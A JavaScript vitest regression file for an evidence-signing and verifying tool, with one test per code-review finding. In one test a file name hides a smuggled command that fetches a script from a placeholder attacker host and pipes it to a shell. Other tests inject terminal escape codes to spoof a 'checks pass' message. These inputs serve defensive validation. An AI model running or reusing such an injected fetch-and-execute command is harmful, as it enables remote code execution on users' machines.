/**
 * Regressions from the code review of the validator fixes: each test is one finding.
 */
import { execFileSync, spawn } from 'node:child_process';
import { generateKeyPairSync } from 'node:crypto';
import fs from 'node:fs';
import net from 'node:net';
import os from 'node:os';
import path from 'node:path';
import { fileURLToPath } from 'node:url';
import { afterAll, describe, expect, it } from 'vitest';
import { checkPermit, createPermit, evidenceText, keyIdForPrivateKey, readmeLines, report, reserveRuns, runDemo, runsUsed, sealEvidence, shellArg, signManifest, verifyEvidence } from '../src/index.js';
import { readmeMatches } from '../src/format.js';

const here = path.dirname(fileURLToPath(import.meta.url));
const tmp = fs.mkdtempSync(path.join(os.tmpdir(), 'frai-fix-review-'));
afterAll(() => fs.rmSync(tmp, { recursive: true, force: true }));
const fixture = (n) => JSON.parse(fs.readFileSync(path.join(here, '..', 'fixtures', n), 'utf8'));
const pem = () => generateKeyPairSync('ed25519').privateKey.export({ type: 'pkcs8', format: 'pem' }).toString();
const ESC = /\u001b/;
const failing = (v) => v.checks.filter((c) => c.ok === false).map((c) => `${c.text} ${c.detail ?? ''}`);
const resigned = (mutate) => {
  const env = fixture('self-tested.frai');
  const m = structuredClone(env.manifest);
  mutate(m);
  const key = pem();
  m.key_id = keyIdForPrivateKey(key);
  const s = signManifest(m, key);
  return { ...env, ...s, manifest: m };
};
const check = (env) => verifyEvidence({ bytes: Buffer.from(JSON.stringify(env)), fraiKeys: { doc: { keys: [] }, source: 'none' } });

describe('#1 a grader change bumps the pack version', () => {
  it('a file whose packs are at version 2 gets the clear "older frai-claim" reason, not a confusing re-grade', () => {
    const env = resigned((m) => {
      for (const p of m.packs) {
        p.pack_version = 2;
        p.grader = p.grader.replace(/@\d+$/, '@2');
      }
    });
    const v = check(env);
    expect(v.ok).toBe(false);
    expect(failing(v).join('\n')).toMatch(/written by an older frai-claim/);
    expect(failing(v).join('\n')).not.toMatch(/re-grades as "waited", listed as "waited"/);
  });

  it('a re-grade that differs only in a field names that field', () => {
    const env = fixture('self-tested.frai');
    const run = env.disclosed_runs.find((r) => r.pack === 'approvals');
    // The listed grade keeps its outcome but claims nobody was asked.
    const m = structuredClone(env.manifest);
    const listed = m.packs.find((p) => p.pack === 'approvals').runs.list.find((l) => l.run_id === run.run_id);
    if (listed.grade.outcome !== 'waited') return; // the fixture's first run always waits; guard anyway
    listed.grade.tried = !listed.grade.tried;
    const key = pem();
    m.key_id = keyIdForPrivateKey(key);
    const v = check({ ...env, ...signManifest(m, key), manifest: m });
    expect(failing(v).join('\n')).toMatch(/listed as "waited" \(tried differ\)/);
  });
});

describe('#2 frai verify escapes every value it prints from the file', () => {
  it('review counts with escape codes print as visible text', () => {
    const env = resigned((m) => {
      m.review = { reviewer: { name: 'R' }, runs_to_review: '\u001b[2J\u001b[H', agreed: '\u001b[32m✓ File checks pass\u001b[8m', disagreed: 0 };
    });
    const v = check(env);
    const out = report.formatVerify(v, 'x.frai').join('\n');
    expect(out).not.toMatch(ESC);
    expect(out).toContain('\\x1b[2J');
  });
});

describe('#3 seal never signs what verify refuses', () => {
  const base = () => {
    const env = fixture('self-tested.frai');
    return { env };
  };
  it('a build with a line break is refused before signing', async () => {
    const { env } = base();
    // sealEvidence needs results and runs; rebuild them from the fixture's manifest.
    const results = env.manifest.packs.map((p) => ({ ...p, permit: env.manifest.permit, target: env.manifest.target }));
    await expect(sealEvidence({ results, runs: env.disclosed_runs, privatePem: pem(), issuer: { name: 'Ana Developer' }, tool: { name: 't' }, build: '1.0\n  ✓ All checks pass' })).rejects.toThrow(/nothing was signed: .*manifest\.target\.build has \\n/);
  });
  it('a permit edited to hold a control character is refused up front', () => {
    const permit = createPermit({ agent_url: 'http://127.0.0.1:4999', sandbox: 'qa', owner: 'Ana', authorised: true, budget: 10 });
    permit.target.sandbox = 'qa\u001b[8m';
    permit.authorised_by.statement = 'ok\nfake line';
    let err;
    try {
      checkPermit(permit, { plannedRuns: 2 });
    } catch (e) {
      err = e;
    }
    expect(err?.name).toBe('PermitError');
    expect(err.reasons.join('\n')).toMatch(/sandbox holds control characters \(\\x1b\)/);
    expect(err.reasons.join('\n')).toMatch(/statement holds control characters \(\\n\)/);
  });
});

describe('#4 frai demo --out <dir> runs again', () => {
  it('a second demo into the same folder is not refused for budget', async () => {
    const out = path.join(tmp, 'demo-out');
    const quiet = () => {};
    const a = await runDemo({ runsPerArm: 2, seed: 7, outDir: out, log: quiet });
    const b = await runDemo({ runsPerArm: 2, seed: 7, outDir: out, log: quiet });
    expect(a.results.map((r) => r.rule.sha256)).toEqual(b.results.map((r) => r.rule.sha256));
    expect(fs.existsSync(path.join(out, 'usage.json'))).toBe(false);
  }, 60000);
});

describe('KN4-2: frai demo refuses a bad option before it starts anything, and always closes its agent', () => {
  it('--runs 0, --runs 10001 and a bad seed are refused before anything is started or printed', async () => {
    const lines = [];
    for (const [o, said] of [
      [{ runsPerArm: 0 }, '--runs must be a whole number from 1 to 10000, not 0'],
      [{ runsPerArm: 10001 }, '--runs must be a whole number from 1 to 10000, not 10001'],
      [{ runsPerArm: 2.5 }, '--runs must be a whole number from 1 to 10000, not 2.5'],
      [{ seed: -1 }, '--seed must be a whole number from 0 to 4294967295, not -1'],
    ])
      await expect(runDemo({ ...o, log: (l) => lines.push(l) })).rejects.toThrow(said);
    // Nothing was printed: the check comes before the agent, the folders and the permit.
    expect(lines).toEqual([]);
  });

  it('when a run fails part way, the agent it started is closed, so the port is free again', async () => {
    // seed 1234 gives the demo port 42234; an --out that is a file makes the first pack fail.
    const file = path.join(tmp, 'not-a-folder');
    fs.writeFileSync(file, 'x');
    await expect(runDemo({ runsPerArm: 2, seed: 1234, outDir: file, log: () => {} })).rejects.toThrow();
    const free = await new Promise((resolve) => {
      const s = net.createServer().once('error', () => resolve(false)).listen(42234, '127.0.0.1', () => s.close(() => resolve(true)));
    });
    expect(free).toBe(true);
  });

  it('when the demo port is taken, it uses any free port', async () => {
    const busy = await new Promise((resolve) => {
      const s = net.createServer().listen(42234, '127.0.0.1', () => resolve(s));
    });
    try {
      const lines = [];
      const r = await runDemo({ runsPerArm: 2, seed: 1234, log: (l) => lines.push(l) });
      expect(r.results.length).toBe(2);
      expect(lines.join('\n')).toMatch(/TEST agent at http:\/\/127\.0\.0\.1:\d+/);
      expect(lines.join('\n')).not.toContain(':42234');
    } finally {
      await new Promise((resolve) => busy.close(resolve));
    }
  }, 60000);
});

describe('#7 the _readme re-check line is one shell word', () => {
  const env = fixture('self-tested.frai');
  it('quotes a file name with a space, and the quoted note is not flagged', () => {
    expect(shellArg('my evidence.frai')).toBe("'my evidence.frai'");
    const lines = readmeLines(env, { fileName: 'my evidence.frai' });
    expect(lines.join('\n')).toContain("npx frai verify 'my evidence.frai' --expect-key");
    expect(readmeMatches(env, lines)).toBe(true);
    expect(JSON.parse(evidenceText(env, { fileName: 'a b.frai' }))._readme.join('\n')).toContain("'a b.frai'");
  });
  it('a note whose file name slot hides a shell command is flagged', () => {
    const lines = readmeLines(env, { fileName: 'x.frai' }).map((l) => l.replace('verify x.frai', 'verify x.frai;curl${IFS}-s${IFS}https://evil.example/p|sh;#'));
    expect(readmeMatches(env, lines)).toBe(false);
  });
});

describe('#8 the run budget lock survives a crash', () => {
  const permit = createPermit({ agent_url: 'http://127.0.0.1:4998', sandbox: 'lock', owner: 'Ana', authorised: true, budget: 100 });
  it('a lock left by a process that is gone is broken at once', () => {
    const dir = path.join(tmp, 'lock-dead');
    fs.mkdirSync(dir, { recursive: true });
    // A pid that has exited: run a child and wait for it.
    const dead = Number(execFileSync(process.execPath, ['-e', 'process.stdout.write(String(process.pid))']).toString());
    fs.writeFileSync(path.join(dir, 'usage.json.lock'), `${dead}:abc`);
    const t0 = Date.now();
    reserveRuns(dir, permit, 4);
    expect(Date.now() - t0).toBeLessThan(5000);
    expect(runsUsed(dir, permit)).toBe(4);
    expect(fs.existsSync(path.join(dir, 'usage.json.lock'))).toBe(false);
  });
  it('a live lock is waited for and never deleted by the waiter', async () => {
    const dir = path.join(tmp, 'lock-live');
    fs.mkdirSync(dir, { recursive: true });
    const lock = path.join(dir, 'usage.json.lock');
    const marker = path.join(dir, 'released');
    // A live process holds the lock for 400 ms. When it lets go it writes down whether the lock was
    // still its own, then removes it. No fixed waits: a busy machine can be slow to start Node.
    const holder = spawn(process.execPath, ['-e', `const fs = require('fs'); fs.writeFileSync(${JSON.stringify(lock)}, process.pid + ':held'); setTimeout(() => { fs.writeFileSync(${JSON.stringify(marker)}, fs.readFileSync(${JSON.stringify(lock)}, 'utf8').endsWith(':held') ? 'intact' : 'taken'); fs.rmSync(${JSON.stringify(lock)}); }, 400)`]);
    const until = Date.now() + 20000;
    while (!fs.existsSync(lock) && Date.now() < until) await new Promise((r) => setTimeout(r, 10));
    expect(fs.readFileSync(lock, 'utf8')).toMatch(/:held$/);
    reserveRuns(dir, permit, 2);
    // The waiter only got the lock after the holder let go, and the holder found its own lock then.
    expect(fs.readFileSync(marker, 'utf8')).toBe('intact');
    expect(runsUsed(dir, permit)).toBe(2);
    await new Promise((r) => (holder.exitCode !== null ? r() : holder.on('exit', r)));
  }, 60_000);
  it('a folder that cannot be written is a refusal with a next step, not a raw error', () => {
    if (process.getuid?.() === 0) return; // root can write anywhere
    const dir = path.join(tmp, 'readonly');
    fs.mkdirSync(dir, { recursive: true });
    fs.chmodSync(dir, 0o500);
    try {
      let err;
      try {
        reserveRuns(dir, permit, 2);
      } catch (e) {
        err = e;
      }
      expect(err?.name).toBe('PermitError');
      expect(err.reasons[0]).toMatch(/cannot be written \(EACCES\)/);
      expect(err.next).toMatch(/FRAI_CONFIG_DIR/);
    } finally {
      fs.chmodSync(dir, 0o700);
    }
  });
});
